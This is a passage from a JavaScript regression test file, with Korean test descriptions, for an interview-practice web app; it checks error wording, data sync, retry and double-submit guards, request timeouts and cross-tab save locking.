    ok(f({ message: "Could not find the table 'public.practice_tasks' in the schema cache", code: 'PGRST205' }) === '아직 준비되지 않은 기능이에요. 담당자에게 알려 주세요.', '표가 없으면(SQL 실행 전) "아직 준비되지 않은 기능"');
    ok(f({ message: 'x', code: '42703' }).startsWith('아직 준비되지') && f({ message: 'relation "x" does not exist' }).startsWith('아직 준비되지') && f({ message: 'Could not find the function public.f(a) in the schema cache', code: 'PGRST202' }).startsWith('아직 준비되지'), '칸·DB 함수가 없을 때도');
    ok(f({ message: 'Auth session missing!' }).startsWith('로그인이 만료됐어요'), "'Auth session missing!' → 로그인 만료");
    ok(f({ message: 'Edge Function returned a non-2xx status code' }).startsWith('서버 기능이 지금 응답하지 않아요') && f({ message: 'Failed to send a request to the Edge Function' }).startsWith('서버 기능이'), '서버 함수 실패는 영어 원문 대신 우리말');
    ok(f({ message: 'Failed to fetch' }).startsWith('인터넷 연결') && f({ message: 'new row violates row-level security policy' }).startsWith('권한이 없어') && f({ message: 'JWT expired' }).startsWith('로그인이 만료') && f({ message: '???' }) === '잠시 후 다시 시도해 주세요.', '예전 안내는 그대로');
    ok(f({ message: 'Edge Function returned a non-2xx status code' }) && mk(false, false)({ message: 'Edge Function x' }).startsWith('인터넷 연결'), '인터넷이 끊겼으면 인터넷 안내가 먼저');
    ok(/\(Could not find the table/.test(mk(true)({ message: "Could not find the table 'public.x' in the schema cache" })), '관리자에게는 원문을 짧게 덧붙임 (예전 그대로)');
  }
  console.log('[17] 관리자 대화 기록 복사: 거절되면 알림');
  { const src = fnSrc('function loopCopy(){'); ok(src.includes("showToast('대화 기록을 복사했어요')).catch(()=>showToast('복사하지 못했어요"), '복사가 거절되면 "복사하지 못했어요" (예전엔 아무 말 없음)'); }
  console.log('[18] 화면 높이(dvh): 모르는 예전 브라우저용 vh를 먼저 둠');
  { const fs = require('fs'), path = require('path'); const dir = path.join(__dirname, '..', '..', 'css'); const bad = [];
    for (const f of fs.readdirSync(dir)) { if (!f.endsWith('.css') || f.startsWith('07')) continue;
      const s = fs.readFileSync(path.join(dir, f), 'utf8').replace(/\/\*[\s\S]*?\*\//g, ''); const re = /([a-z-]+)\s*:\s*([^;{}]*\bdvh[^;{}]*)/g; let m;
      while ((m = re.exec(s))) { const pre = s.slice(s.lastIndexOf('{', m.index) + 1, m.index); if (!new RegExp('(^|[;{\s])' + m[1] + '\s*:[^;{}]*\d(vh)\b').test(pre)) bad.push(f + ': ' + m[0]); } }
    ok(bad.length === 0, 'dvh를 쓰는 높이마다 같은 칸에 vh가 먼저 있음' + (bad.length ? ' — 빠진 곳: ' + bad.join(' / ') : ''));
  }
  console.log('[19] 연습 준비 자료: 서버 것을 못 읽었으면 덮어쓰지 않고, 늦게 읽히면 합침 (PrepSync)');
  { const mk = () => { const store = {}, ups = [], reads = [];
      const localStorage = { get length() { return Object.keys(store).length; }, key: i => Object.keys(store)[i], getItem: k => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); } };
      const sb = { from: () => ({ select: () => ({ eq: () => ({ maybeSingle: () => { if (c.srvNow) return Promise.resolve({ data: JSON.parse(JSON.stringify(c.srvNow)), error: null }); const d = deferred(); reads.push(d); return d.p; } }) }), upsert: row => { ups.push(JSON.parse(JSON.stringify(row))); return Promise.resolve({ error: c.upErr || null }); } }) };
      const c = vm.createContext({ console: { warn() {} }, Date, Object, Array, Set, JSON, Promise, String, localStorage, sb, setTimeout: (f, ms) => setTimeout(f, ms / 100), clearTimeout,
        state: { currentUser: { id: 'u1' } }, StartFlow: { exps: [], s: null } });
      vm.runInContext(obj('PrepSync') + '\nthis.P = PrepSync;', c); return { c, P: c.P, ups, reads }; };
    const srv = { experiences: [{ id: 's1', text: '동아리' }, { id: 's2', text: '봉사' }], prep: { a: { q1: { memo: '서버 메모' } } }, profile: { grade: '1', dept: '경영학과', org: '국민은행' } };
    { const { c, P, ups, reads } = mk();
      const p1 = P.pull(); reads[0].rej(new Error('Failed to fetch')); await p1; ok(P.loaded && !P.ok, '못 읽으면: 기다리던 화면은 넘어가되(loaded) 읽은 것으로 두지 않음(ok 아님)');
      c.StartFlow.exps.push({ id: 'e1', text: '새 경험' });
      const f = P.flush(); await ticks(); reads[1].rej(new Error('Failed to fetch')); const r = await f;
      ok(ups.length === 0 && r.ok === false && r.local === true && P._dirty, '저장할 때 다시 읽어도 못 읽으면 서버에 쓰지 않음 (예전엔 경험 1개로 서버 30개를 덮어씀)');
      ok(P.notSaved(r).includes('서버에 저장하지 않았어요') && P.notSaved({ ok: false }).includes('서버에 저장하지 못했어요'), '알림 글');
      const p3 = P.pull(); reads[2].res({ data: srv, error: null }); await p3; await new Promise(r2 => setTimeout(r2, 40)); await ticks();
      if (reads[3]) reads[3].res({ data: srv, error: null }); await ticks(); await ticks();   // 2026-12-09 J: 쓰기 직전에 한 번 더 읽음
      ok(c.StartFlow.exps.map(e => e.id).join() === 's1,s2,e1', '다시 읽히면 서버 경험 뒤에 이 기기 것을 붙임');
      ok(ups.length === 1 && ups[0].experiences.map(e => e.id).join() === 's1,s2,e1' && ups[0].profile.dept === '경영학과' && !P._dirty, '미뤄 둔 저장을 그때 함 — 서버 것을 지우지 않음');
    }
    { const { c, P, ups, reads } = mk(); P.profile = { grade: '3', dept: '' };
      const p1 = P.pull(); c.StartFlow.exps.push({ id: 'e9', text: '기다리는 사이 더한 것' }); reads[0].res({ data: srv, error: null }); await p1;
      ok(c.StartFlow.exps.map(e => e.id).join() === 's1,s2,e9', '늦게 읽혀도 그사이 더한 경험을 버리지 않음 (예전엔 서버 것을 버림)');
      ok(P.profile.grade === '3' && P.profile.dept === '경영학과' && P.profile.org === '국민은행', '읽기 전에 고친 학년은 남기고, 빈 값은 서버 값으로');
      c.srvNow = srv; c.upErr = { message: 'x' }; const r = await P.flush(); ok(r.ok === false && !r.local && ups.length === 1, '서버 쓰기 오류면 { ok:false } (학년·학과 창이 "저장했어요"를 띄우지 않게)');
      c.upErr = null; ok((await P.flush()).ok === true, '잘 쓰면 { ok:true }');
    }
    { const { c, P, reads } = mk(); const p1 = P.pull(); c.state.currentUser = { id: 'u2' }; reads[0].res({ data: srv, error: null }); await p1;
      ok(c.StartFlow.exps.length === 0 && !P.ok && !P.loaded, '읽는 사이 계정이 바뀌면 앞 사람 경험을 넣지 않음'); }
    const sv = fnSrc('  async save(k){');
    ok((sv.match(/const r = await PrepSync\.flush\(\); if\(r && !r\.ok\) return showToast\(PrepSync\.notSaved\(r\), 'warn'\);/g) || []).length === 2, "학년·학과·기관·직무 저장: 서버에 못 쓰면 '저장했어요' 대신 알림");
    ok(/if\(!PrepSync\.ok\) await Promise\.race/.test(fnSrc('  async render(quick){')) && /PrepSync\.ok = false; PrepSync\._dirty = false;/.test(fnSrc('function userScopeReset(')), '프로필은 못 읽었으면 다시 읽음 · 계정 바뀌면 ok도 비움');
  }
  console.log('[20] 불러오기 실패를 "기록 없음"과 나눔 (홈 요약·성장 화면·답변 노트·면접 후기·승인 요청)');
  { const hx = fnSrc('function renderHomeExtras(history, isAdmin, expired){');
    ok(/fg\.hidden = history\.length > 0 \|\| !!state\.historyError;/.test(hx) && /if\(!history\.length && state\.historyError\) box\.innerHTML = '[^']*불러오지 못했어요[^\n]*onclick="renderDashboard\(\)">다시 불러오기/.test(hx) && /else if\(!history\.length\) box\.innerHTML = '<p class="qa-empty">아직 면접 기록이 없어요/.test(hx), "홈: 못 읽었으면 '처음이라면' 안내를 숨기고 요약 칸에 '불러오지 못했어요 · 다시 불러오기'");
    ok(/if\(line && !all\.length && state\.historyError\) line\.innerHTML = `[^`]*면접 기록을 불러오지 못했어요[^`]*renderDashboard\(\)/.test(fnSrc('async function renderGrowthPage(){')), '성장 화면도 같음 (renderDashboard가 성장 화면을 다시 그림)');
    // 답변 노트
    const mkN = (fail) => { const res = (d) => Promise.resolve(d);
      const sb = { from: t => { const q = { select: () => q, eq: () => q, order: () => q, limit: () => q, in: () => q, then: (a, b) => res(fail.includes(t) ? { data: null, error: { message: 'Failed to fetch' } } : { data: [], error: null }).then(a, b) }; return q; } };
      const c = vm.createContext({ console, Promise, Object, Array, String, Math, Date, sb, PracticeKit: { uid: () => 'u1' }, Rubric: { detectType: () => 'intro' } });
      vm.runInContext(obj('AnswerNote') + '\nthis.N = AnswerNote;', c); return c.N; };
    let N = mkN(['answer_notes']); await N.load(); ok(N.loadErr && N.data, '정해 둔 답을 못 읽으면 loadErr (다른 화면은 예전처럼 data로 계속)');
    N = mkN(['answer_retries']); await N.load(); ok(!N.loadErr, '다시 답하기 기록 같은 보조 자료만 못 읽으면 예전처럼 보여 줌');
    N = mkN(['interview_records']); await N.load(); ok(!!N.loadErr, '면접 기록을 못 읽어도 loadErr');
    ok(/try\{ await this\.load\(\); if\(this\.loadErr\) throw this\.loadErr; \}catch\(e\)\{ this\.data = null;[^\n]*노트를 불러오지 못했어요\. \$\{escapeHtml\(friendlyErr\(e\)\)\}/.test(APP.slice(APP.indexOf('const AnswerNote = {'), APP.indexOf('const AnswerNote = {') + 9000)), '노트 화면: 빈 노트 대신 "불러오지 못했어요" (다음에 다시 읽게 data 비움)');
    // 면접 후기 · 승인 요청
    const mkL = (name, fail) => { const sb = { from: () => { const q = { select: () => q, eq: () => q, order: () => q, limit: () => Promise.resolve(fail ? { data: null, error: { message: 'Failed to fetch' } } : { data: [], error: null }) }; return q; } };
      const c = vm.createContext({ console: { warn() {} }, Promise, sb, state: { currentUser: { id: 'u1' } } }); vm.runInContext(obj(name) + '\nthis.X = ' + name + ';', c); return c.X; };
    let X = mkL('RealReport', true); X.isUser = () => true; await X.load(); ok(X.err === true && X.mine.length === 0, '면접 후기: 못 읽으면 err');
    X = mkL('RealReport', false); X.isUser = () => true; await X.load(); ok(X.err === false, '읽으면 err 풀림');
    ok(APP.includes("this.err ? '<p class=\"rr-dr-empty\">남긴 질문을 불러오지 못했어요."), "남긴 질문 칸: 못 읽은 것과 '아직 없어요'를 나눔");
    X = mkL('Approval', true); await X.load(); ok(X.err === true && X.last === null, '승인 요청: 못 읽으면 err');
    ok(/if\(note && this\.err && !r\) note\.textContent = '보낸 요청을 불러오지 못했어요[^']*이미 보냈다면 다시 보내지 않아도 돼요/.test(APP.slice(APP.indexOf('const Approval = {'), APP.indexOf('const Approval = {') + 6000)), '승인 화면: 이미 보냈다면 다시 보내지 않아도 된다고 알림');
  }
  console.log('[21] 학생·교직원 화면: 영어 오류 원문 대신 우리말 (errText·friendlyErr)');
  { const c = vm.createContext({ String, navigator: { onLine: true }, state: { currentUser: { isAdmin: false } } });
    vm.runInContext(fnSrc('function friendlyErr(e){') + '\n' + fnSrc('function errText(e){') + '\nthis.t = errText;', c);
    ok(c.t(new Error('AI 사용 횟수를 다 썼어요')) === 'AI 사용 횟수를 다 썼어요' && c.t(new Error('new row violates row-level security policy')).startsWith('권한이 없어') && c.t(new Error('Failed to fetch')).startsWith('인터넷 연결') && c.t(null) === '잠시 후 다시 시도해 주세요.', '앱이 만든 우리말은 그대로, 영어 원문은 우리말 안내로');
    const gone = ["'불러오지 못했어요: ' + r.error.message", '메모를 불러오지 못했어요: ${escapeHtml(r.error.message)}', '의견을 불러오지 못했어요: ${escapeHtml(fb.error.message)}', '공지를 불러오지 못했어요: ${escapeHtml(nt.error.message)}', '기록을 불러오지 못했어요: ${escapeHtml(r.error.message)}', "(r && r.error && r.error.message) || '인터넷 연결을 확인해 주세요'",
      '답변 기록을 불러오지 못했습니다: ${escapeHtml(error.message)}', "'활동 기록을 불러오지 못했습니다: '+error.message", "'저장하지 못했어요. ' + (e && e.message || '')", "'파일 내용을 읽지 못했어요: '+(err.message||err)", '불러오지 못했습니다: ${escapeHtml(error.message)}',
      "'다시 채점하지 못했어요. ' + (e.message || e)", "showToast(e.message || '맞춰 보지 못했어요'", "showToast(e.message || 'AI가 답하지 못했어요'", "다시 열어 주세요. (${escapeHtml(e.message || e)})", "escapeHtml(e.message || 'AI가 답하지 못했어요')", "기관 목록을 불러오지 못했어요. (${escapeHtml(e.message || e)})", "질문을 불러오지 못했어요. (${escapeHtml(error.message)})", "showToast(String(e.message || e), 'warn')"];
    const left = gone.filter(g => APP.includes(g)); ok(left.length === 0, '학교 관리·학생 화면 23곳에 영어 원문을 그대로 띄우던 줄이 남지 않음' + (left.length ? ' — 남은 것: ' + left.join(' / ') : ''));
    ok(!APP.includes("(${escapeHtml(this.d.errs.join(' · '))}). supabase/clone/007~010 적용을 확인해 주세요.</p>") && APP.includes("${state.currentUser && state.currentUser.isAdmin ? '(' + escapeHtml(this.d.errs.join(' · ')) + ') supabase/clone/007~010 적용을 확인해 주세요.' : '인터넷 연결을 확인한 뒤 다시 열어 주세요."), '학교 관리: 개발자용 SQL 안내는 관리자에게만, 교직원에게는 무엇을 못 읽었는지만');
  }
  console.log('[22] 로그인: 저장 공간이 가득 차 오류가 나도 버튼이 멈추지 않음 (handleLogin·LoginStore)');
  { const run = async (throws, after) => { const store = { 'zp_ibq_used:a:1': 'x', 'zp_univq_recent_a': 'x', 'zp_pz_miss': '{}', 'stenotalk_pending_rec_a': 'KEEP', 'stenotalk_iv_draft_a': 'KEEP', 'stenotalk_pnotes_a': 'KEEP', 'zp_prep_a_x': 'KEEP', 'zp_rc_mytpl:a': 'KEEP' };
      const localStorage = { get length() { return Object.keys(store).length; }, key: i => Object.keys(store)[i], removeItem: k => { delete store[k]; } };
      const els = { 'login-id': { value: 'a@b.c', focus() {} }, 'login-pw': { value: 'pw', focus() {} }, 'btn-login': { textContent: '로그인', disabled: false } };
      const alerts = []; let n = 0;
      const sb = { auth: { signInWithPassword: async () => { const t = throws[n++]; if (t) throw t; return after; } } };
      const c = vm.createContext({ console: { warn() {}, error() {} }, Promise, String, localStorage, sb, document: { getElementById: id => els[id] || null }, LoginId: { toEmail: s => s },
        showLoginAlert: (a, b) => alerts.push([a, b]), hideLoginAlert() {}, authErrorMessage: () => '이메일 또는 비밀번호가 맞지 않아요', friendlyErr: e => '우리말:' + e.message, state: {} });
      vm.runInContext(obj('LoginStore') + '\n' + fnSrc('async function handleLogin(){') + '\nthis.go = handleLogin;', c);
      await c.go(); return { els, alerts, store, n }; };
    const Q = () => Object.assign(new Error('The quota has been exceeded.'), { name: 'QuotaExceededError', code: 22 });
    let r = await run([Q(), Q()]);
    ok(r.els['btn-login'].textContent === '로그인' && !r.els['btn-login'].disabled && /저장 공간이 가득 차/.test(r.alerts[0][0]) && r.n === 2, "저장 공간이 차면: 작은 기록 정리 뒤 한 번 더 → 그래도 안 되면 안내, 버튼은 '로그인'으로 (예전엔 '로그인 중…'에서 멈춤)");
    ok(Object.keys(r.store).filter(k => r.store[k] === 'KEEP').length === 5 && !('zp_ibq_used:a:1' in r.store) && !('zp_univq_recent_a' in r.store) && !('zp_pz_miss' in r.store), '지운 것은 다시 만들어지는 작은 기록뿐 — 못 올린 면접 기록·이어하기 답변·메모·내 문장은 남김');
    r = await run([Q()], { data: null, error: { message: 'Invalid login credentials' } });
    ok(r.n === 2 && r.alerts[0][0] === '이메일 또는 비밀번호가 맞지 않아요' && !r.els['btn-login'].disabled, '정리 뒤 다시 하면 보통 로그인 흐름으로 이어짐');
    r = await run([new TypeError('Failed to fetch')]);
    ok(r.n === 1 && r.alerts[0][0] === '로그인하지 못했어요.' && r.alerts[0][1] === '우리말:Failed to fetch' && !r.els['btn-login'].disabled, '다른 오류가 던져져도 버튼이 풀리고 우리말 안내 (저장 공간 아니면 정리하지 않음)');
  }
  console.log('[23] 세 번째 훑어보기: 두 번 보내기·실패를 알리지 않던 것');
  { // 토론: 시간 끝 자동 보내기와 학생이 누른 보내기가 겹쳐도 한 번만
    const d = deferred(); let asks = 0;
    const els = { 'pk-ans': { value: '저는 이 주제에 찬성합니다. 이유는 두 가지입니다.' }, 'dbt-next': { disabled: false, textContent: '' } };
    const c = vm.createContext({ console, Promise, document: { getElementById: id => els[id] || null }, showToast() {}, PracticeKit: { stopMic() {} }, errText: e => String(e), friendlyErr: e => String(e) });
    vm.runInContext(obj('Debate') + '\nthis.D = Debate;', c); const D = c.D;
    D.s = { kind: 'debate', rounds: [] }; D.stopTimer = () => {}; D.ask = () => { asks++; return d.p; }; D.speak = () => {};
    const p1 = D.submit(1), p2 = D.submit(1); d.res({ rebut: '반론' }); await p1; await p2;
    ok(asks === 1 && D.s.rounds.filter(r => r.role === 'me').length === 1 && !D._sub, '보내는 중에 또 부르면 무시 (같은 답·AI·기록 두 번이던 것)');
    const src = APP.slice(APP.indexOf('const Debate = {'), APP.indexOf('const Debate = {') + 30000);
    ok(/setTimeout\(\(\)=>\{ if\(my !== this\._rseq \|\| this\._sub \|\| !ta \|\| !ta\.isConnected\) return;/.test(src), '시간 끝 0.9초 뒤 자동 보내기: 이미 보냈거나 화면이 바뀌었으면 안 함');
    ok(APP.includes("console.warn('[토론 기록 저장 실패]', r.error.message); showToast('피드백은 볼 수 있지만 지난 연습에 저장하지 못했어요"),'토론 기록 저장 실패를 알림');
  }
  { // 관리자 AI 횟수 +10 두 번
    const d = deferred(); const ups = [];
    const sb = { from: () => ({ update: v => ({ eq: () => { ups.push(v.ai_bonus); return ups.length === 1 ? d.p : Promise.resolve({ error: null }); } }) }) };
    const toasts = []; const c = vm.createContext({ console, Promise, sb, state: { adminUsers: [{ id: 'u', name: '가', ai_bonus: 0 }] }, showToast: (m) => toasts.push(m), renderAdmin: async () => {}, openAdminUserDetail() {} });
    vm.runInContext(fnSrc('async function adminAddAiBonus(userId, n){') + '\nthis.go = adminAddAiBonus;', c);
    const p1 = c.go('u', 10), p2 = c.go('u', 10); d.res({ error: null }); await p1; await p2;
    ok(ups.length === 1 && /저장하는 중/.test(toasts[0]) && c.state.adminUsers[0].ai_bonus === 10, '저장 중에 또 누르면 받지 않음 — 덮어써 +10만 남고 알림은 두 번이던 것');
    await c.go('u', 30); ok(ups[1] === 40, '끝난 뒤에는 다시 누를 수 있음');
  }
  { // 새 분야 요청: 실패 뒤 다시 보내도 캡처를 또 올리지 않음
    const uploads = []; let fail = true;
    const els = { 'pd-rj-field': { value: 'pubcorp', focus() {} }, 'pd-rj-memo': { value: '' }, 'pd-rj-date': { value: '' }, 'pd-rj-send': { disabled: false, textContent: '' } };
    const sb = { storage: { from: () => ({ upload: (p) => { uploads.push(p); return Promise.resolve({ error: null }); } }) }, from: () => ({ insert: () => Promise.resolve({ error: fail ? { message: 'Failed to fetch' } : null }) }) };
    const c = vm.createContext({ console: { warn() {} }, Promise, Date, String, sb, document: { getElementById: id => els[id] || null }, state: { currentUser: { id: 'me' } }, showToast() {}, rrFieldName: x => x, Activity: { log() {} }, Approval: { shrink: async f => f } });
    vm.runInContext(obj('Rejoin') + '\nthis.R = Rejoin;', c); const R = c.R; R.load = async () => {}; R.render = () => {};
    const file = { name: 'a.png', size: 1000, type: 'image/png' }; R.file = file;
    await R.submit(); await R.submit(); ok(uploads.length === 1, '요청 저장이 두 번 실패해도 같은 캡처는 한 번만 올림 (예전엔 누를 때마다 새로 올려 지울 수 없는 캡처가 쌓임)');
    fail = false; await R.submit(); ok(uploads.length === 1 && R._up === null, '세 번째에 요청이 저장되면 앞서 올린 캡처를 씀');
    R.file = { name: 'b.png', size: 1000, type: 'image/png' }; fail = true; await R.submit(); ok(uploads.length === 2, '다른 파일을 고르면 새로 올림');
  }
  ok(APP.includes("showToast('권한은 저장했지만 승인 요청을 승인으로 바꾸지 못했어요.") && APP.includes("else showToast('AI 정리는 받았지만 저장하지 못했어요."), '관리자 승인 상태 바꾸기 실패·실제 면접 복기 AI 정리 저장 실패를 알림');
  ok(APP.includes('onclick="PracticeKit.startReview(${escapeHtml(JSON.stringify(Q.map(q=>({ q }))))})"') && APP.includes('<tr class="${escapeHtml(r.status)}">'), '친구와 함께 연습: 질문 글을 버튼 코드에 넣을 때 통째로 escapeHtml');

  console.log('[24] 세 번째 훑어보기: 잘못 세던 숫자·이름');
  { const c = vm.createContext({ console }); vm.runInContext(obj('TaskCalc') + '\nthis.T = TaskCalc;', c); const T = c.T;
    ok(T.pd({ dept: '경영학과', dept0: '' }) === '' && T.pd({ dept: '경영학과', dept0: '경영학과' }) === '경영학과' && T.pd({ dept: '심리학과' }) === '심리학과', '과제 대상 학과: 학과 칸이 빈 학생(메모에서 읽은 학과)은 학과 과제 대상이 아님 — 학생 쪽은 과제를 못 받음');
    ok((APP.match(/TaskCalc\.forMe\(t, TaskCalc\.pd\(p\)\)/g) || []).length === 3 && APP.includes('TaskCalc.forMe({ depts }, TaskCalc.pd(p))') && !/TaskCalc\.forMe\([^)]*, p\.dept\)/.test(APP), '교직원 화면의 과제 대상 셈 4곳 모두 같은 기준');
    ok(APP.includes("dept: d, dept0: p.dept || '', role:"), '학교 관리가 읽을 때 실제 학과 칸을 남겨 둠');
  }
  { const fixed = new Date(2026, 11, 9, 10, 0, 0).getTime(); class FD extends Date { constructor(...a) { if (a.length) super(...a); else super(fixed); } static now() { return fixed; } }
    const c = vm.createContext({ Date: FD, Math, formatDateShort: () => 'x' }); vm.runInContext(L.find(l => l.startsWith('  ago(iso){')).replace(/^\s*ago\(iso\)\{/, 'function ago(iso){').replace(/\},\s*(\/\/.*)?$/, '}') + '\nthis.a = ago;', c);
    ok(c.a(new Date(2026, 11, 8, 23, 30).toISOString()) === '어제' && c.a(new Date(2026, 11, 7, 20, 0).toISOString()) === '2일 전' && c.a(new Date(2026, 11, 9, 0, 5).toISOString()) === '오늘', "'오늘·어제'를 날짜로 셈 (어제 밤 11시 반이 '오늘', 그제 저녁이 '어제'로 보이던 것)");
  }
  { const rs = APP.slice(APP.indexOf('  rpStats('), APP.indexOf('  rpStats(') + 9000);
    ok(/local: DB\.filter\(r=>r\.score != null && r\.feedback && r\.feedback\.local\)\.length/.test(APP) && APP.includes("!D.local ? 'AI 피드백 100점 기준' : D.local >= D.scN ? '기본 점검(AI 아님) 100점 기준'"), '이용 보고서 토론 평균: 기본 점검(AI 아님) 점수를 AI 점수로 부르지 않음 (실제 그리기는 [59])');
    void rs;
    ok(/let g = null; try\{ g = this\.calc\(School\.d\.students, \{ s: 0, e: Infinity, dept: p\.dept \|\| this\.NONE \}\)/.test(APP), "학생 상세 '학과 평균': 역량 성장 칸에서 고른 기간·분야와 상관없이 그 학생 학과");
    const gp = fnSrc('async function renderGrowthPage(){');
    ok(/const topAll = all\.length \? Math\.max\(\.\.\.all\.map\(h=>h\.score\|\|0\)\) : null;/.test(gp) && gp.includes('`${70-topAll}점 남음`') && gp.includes('`${80-topAll}점 남음`') && !gp.includes('${70-a}점') && !gp.includes('${80-best}점'), "이정표 '첫 70점·첫 80점' 남은 점수: 지금까지 가장 높은 점수 기준");
    ok(gp.includes("d==null?'':(d===0?'변화 없음':"), "평균이 그대로면 '▲ 0점' 대신 '변화 없음'");
  }
  console.log('[25] 네 번째 훑어보기: 학교 관리 자료를 종일 그대로 쓰지 않음');
  { const S = obj('School'); const c = vm.createContext({ Date, Promise, console: { warn() {} }, state: { currentUser: { id: 'st' } } });
    vm.runInContext(S + '\nthis.S = School;', c); const Sc = c.S; let loads = 0, renders = 0;
    Sc.closeStudent = () => {}; Sc.paintNav = () => {}; Sc.render = () => { renders++; }; Sc.load = async () => { loads++; Sc.d = { at: Date.now() }; };
    Sc.d = { at: Date.now() - 5 * 60000 }; Sc.show('overview'); await ticks(); ok(loads === 0 && renders === 1, '읽은 지 5분이면 그대로 그림');
    Sc.d = { at: Date.now() - 16 * 60000 }; Sc.show('students'); await ticks(); ok(loads === 1 && Sc.d && Date.now() - Sc.d.at < 1000, '15분이 넘었으면 메뉴를 누를 때 다시 읽음 (과제 칸도 d.at이 바뀌어 다시 읽음)');
  }
  console.log('[26] K 서버 요청 시간 제한: DB·로그인 30초, 그 밖 150초 (zvFetch)');
  { const line = L.find(l => l.startsWith('const zvFetch = ')); ok(!!line, 'zvFetch 있음');
    const timers = [], cleared = [];
    const mk = (fetchImpl) => { const c = vm.createContext({ AbortController, DOMException, Error, String, Object, fetch: fetchImpl, setTimeout: (f, ms) => { timers.push({ f, ms }); return timers.length; }, clearTimeout: id => cleared.push(id) });
      vm.runInContext(line + '\nthis.z = zvFetch;', c); return c.z; };
    const hang = (input, init) => new Promise((res, rej) => { init.signal.addEventListener('abort', () => rej(init.signal.reason || new Error('aborted'))); });
    const z = mk(hang);
    const p1 = z('https://abc.supabase.co/rest/v1/interview_records?select=*', {}); ok(timers[0].ms === 30000, 'DB 요청은 30초');
    timers[0].f(); let e1 = null; try { await p1; } catch (e) { e1 = e; } ok(e1 && /timeout/i.test(String(e1.message)) && e1.name === 'AbortError', '30초가 지나면 끝나지 않던 요청을 끊음 (예전엔 영영 기다림) — AbortError라 supabase-js가 다시 하지 않음');
    z('https://abc.supabase.co/auth/v1/token?grant_type=password', {}); ok(timers[1].ms === 30000, '로그인 요청도 30초');
    z('https://abc.supabase.co/functions/v1/grade-answer', { method: 'POST' }); ok(timers[2].ms === 150000, '서버 함수·파일은 150초 (AI 채점처럼 오래 걸리는 것)');
    const ac = new AbortController(); const p4 = z('https://abc.supabase.co/rest/v1/x', { signal: ac.signal }); ac.abort(); let e4 = null; try { await p4; } catch (e) { e4 = e; } ok(!!e4, '부르는 쪽이 준 끊는 신호도 그대로 들음');
    const z2 = mk(() => Promise.resolve({ ok: true })); const n0 = cleared.length; await z2('https://abc.supabase.co/rest/v1/y', {}); ok(cleared.length === n0 + 1, '끝나면 시간 재기를 멈춤');
    ok(APP.includes('const sb = supabase.createClient(SUPABASE_URL, SUPABASE_ANON_KEY, { global: { fetch: zvFetch } });'), '연결을 만들 때 씀 (운영 DB 막는 장치 아래 줄)');
    const fe = vm.createContext({ String, navigator: { onLine: true }, state: { currentUser: { isAdmin: false } } }); vm.runInContext(fnSrc('function friendlyErr(e){') + '\nthis.f = friendlyErr;', fe);
    ok(/응답이 늦어지고/.test(fe.f(e1)) && /응답이 늦어지고/.test(fe.f({ message: 'TimeoutError: 요청 시간 초과(timeout)' })), "끊기면 '응답이 늦어지고 있어요' 안내");
  }
  console.log('[27] A 로그인이 끊긴 창에서 저장: 권한 오류여도 보관, 보관본을 지우지 않음');
  { const mkSess = (sid) => ({ auth: { getSession: async () => ({ data: { session: sid ? { user: { id: sid } } : null } }) } });
    const run = async (sid) => { const c = vm.createContext({ sb: mkSess(sid), state: { currentUser: { id: 'u1' } } }); vm.runInContext(fnSrc('async function saveSessionLost(){') + '\nthis.f = saveSessionLost;', c); return c.f(); };
    ok(await run(null) === true && await run('u2') === true && await run('u1') === false, '로그인 없음·다른 계정이면 끊긴 것, 같은 계정이면 아님');
    const mkPS = (sid) => { const store = {}, toasts = [];
      const c = vm.createContext({ console: { warn() {} }, JSON, Array, Promise, sb: mkSess(sid), state: { currentUser: { id: 'u1' } }, navigator: { onLine: true }, showToast: t => toasts.push(t), Feedback: { auto() {} }, setSaveBanner() {}, document: { getElementById: () => null },
        localStorage: { getItem: k => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); }, removeItem: k => { delete store[k]; } } });
      vm.runInContext(fnSrc('async function saveSessionLost(){') + '\n' + fnSrc('function saveErrPermanent(e){') + '\nfunction saveLocked(p, r){ return savePayloadOnce(p, r); }\nasync function savePayloadOnce(){ const e = new Error("new row violates row-level security policy"); e.sbErr = { code: "42501", message: e.message }; throw e; }\n' + obj('PendingSave') + '\nthis.P = PendingSave;', c);
      c.P.add({ pid: 'p1', uid: 'u1', rec: {}, answers: [] }); return c; };
    { const c = mkPS(null); await c.P.flush(); ok(c.P.list('u1').length === 1, '다른 창에서 로그아웃한 창: 보관본을 올리지도 지우지도 않음 (예전엔 권한 오류로 지움)'); }
    { const c = mkPS('u1'); await c.P.flush(); ok(c.P.list('u1').length === 0, '로그인이 살아 있는데 권한 오류면 예전처럼 버림 (다시 해도 안 됨)'); }
    const sv = fnSrc('async function saveInterviewRecord(durationLabel){');
    ok(sv.includes('const lost = saveErrPermanent(lastErr) && await saveSessionLost();') && sv.includes('const kept = (!saveErrPermanent(lastErr) || lost) && PendingSave.add(p);') && sv.includes("이 계정으로 다시 로그인하면 자동으로 저장해요"), '면접 끝 저장: 로그인이 끊겨 거절되면 기기에 보관하고 그렇게 알림');
  }
  console.log('[28] B 같은 기록을 두 창이 동시에 올리지 않음 (navigator.locks)');
  { const q = {}; const locks = { request: (n, cb) => { const prev = q[n] || Promise.resolve(); const run = prev.then(() => cb()); q[n] = run.catch(() => {}); return run; } };
    let act = 0, max = 0; const c = vm.createContext({ navigator: { locks }, savePayloadOnce: async () => { act++; max = Math.max(max, act); await ticks(3); act--; return 'r1'; } });
    vm.runInContext(fnSrc('function saveLocked(p, isRetry){') + '\nthis.f = saveLocked;', c);
    await Promise.all([c.f({ pid: 'p1' }, true), c.f({ pid: 'p1' }, true)]); ok(max === 1, '같은 기록은 한 번에 한 창만 올림 (예전엔 두 창이 같이 넣어 답변이 두 번)');
    const c2 = vm.createContext({ navigator: {}, savePayloadOnce: async () => 'r2' }); vm.runInContext(fnSrc('function saveLocked(p, isRetry){') + '\nthis.f = saveLocked;', c2); ok(await c2.f({ pid: 'p2' }) === 'r2', '잠금을 못 쓰는 브라우저는 예전처럼 바로');
    const fl = APP.slice(APP.indexOf('const PendingSave = {'), APP.indexOf('const PendingSave = {') + 4000); ok(fl.includes('if(!this.list(uid).some(x=>x.pid === p.pid)) continue;') && fl.includes('await saveLocked(p, true);'), '보관함 올리기: 다른 창이 그사이 올린 것은 건너뜀');
    ok(APP.includes("data = c.data; error = null; isRetry = true;"), '이미 있던 기록이면 답변 수를 먼저 셈 (첫 저장이어도)');
  }
  console.log('[29] C 다른 창이 면접 중이면 "중간에 끊겼어요"를 띄우지 않음 (IvLock)');
